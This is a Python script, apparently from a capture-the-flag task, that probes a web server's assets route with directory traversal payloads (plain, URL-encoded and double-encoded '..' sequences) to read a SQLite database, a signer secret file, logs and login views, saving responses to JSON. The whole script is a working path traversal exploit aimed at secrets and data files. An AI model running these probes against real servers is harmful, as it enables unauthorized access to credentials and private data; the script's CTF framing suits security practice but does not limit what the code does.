#!/usr/bin/env python3
import argparse
import hashlib
import json
import urllib.parse
import urllib.request


def fetch(base, path):
    url = urllib.parse.urljoin(base.rstrip("/") + "/", path)
    req = urllib.request.Request(url, headers={"User-Agent": "codex-ctf-assets-path/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            raw = r.read()
            return {
                "path": path,
                "url": url,
                "status": r.status,
                "headers": dict(r.headers.items()),
                "len": len(raw),
                "sha256": hashlib.sha256(raw).hexdigest(),
                "preview": raw[:400].decode("utf-8", "replace"),
            }
    except urllib.error.HTTPError as e:
        raw = e.read()
        return {
            "path": path,
            "url": url,
            "status": e.code,
            "headers": dict(e.headers.items()),
            "len": len(raw),
            "sha256": hashlib.sha256(raw).hexdigest(),
            "preview": raw[:400].decode("utf-8", "replace"),
        }
    except Exception as e:
        return {"path": path, "url": url, "error": type(e).__name__, "message": str(e)}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_assets_path_probe.json")
    args = ap.parse_args()
    paths = [
        "assets/style.css",
        "assets/../style.css",
        "assets/../views/login.html",
        "assets/%2e%2e/views/login.html",
        "assets/%2e%2e/%2e%2e/app/views/login.html",
        "assets/%2e%2e/%2e%2e/app/data/whcms.sqlite",
        "assets/%2e%2e/%2e%2e/run/whcms/signer_secret",
        "assets/%2e%2e/%2e%2e/app/logs/uov-selftest.log",
        "assets/%252e%252e/%252e%252e/run/whcms/signer_secret",
    ]
    results = []
    for path in paths:
        res = fetch(args.base, path)
        results.append(res)
        print(path, "->", res.get("status", res.get("error")), "len", res.get("len"), "ctype", res.get("headers", {}).get("Content-Type"), "preview", repr(res.get("preview", "")[:120]))
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "results": results}, f, indent=2, sort_keys=True)


if __name__ == "__main__":
    main()
